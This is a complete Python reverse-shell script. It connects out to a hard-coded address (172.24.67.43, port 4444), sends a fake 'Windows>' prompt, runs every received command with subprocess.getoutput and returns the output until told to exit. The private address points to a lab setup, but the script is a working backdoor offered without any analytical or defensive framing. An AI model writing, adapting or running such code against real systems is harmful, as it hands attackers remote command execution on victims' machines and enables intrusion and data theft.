import socket
import subprocess
import os
from datetime import datetime

HOST = "172.24.67.43"
PORT = 4444

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))

# Send a welcome message so you know it connected
s.send(b"[+] Connected to Windows!\n")

while True:
    try:
        # Send a fake prompt
        s.send(b"Windows> ")
        
        command = s.recv(4096).decode().strip()
        
        if not command:
            continue
            
        if command.lower() in ["exit", "quit"]:
            s.send(b"Bye!\n")
            break

        # Run the command and send the output back
        output = subprocess.getoutput(command)
        s.send(output.encode() + b"\n")
        
    except Exception as e:
        s.send(f"Error: {str(e)}\n".encode())
        break

s.close()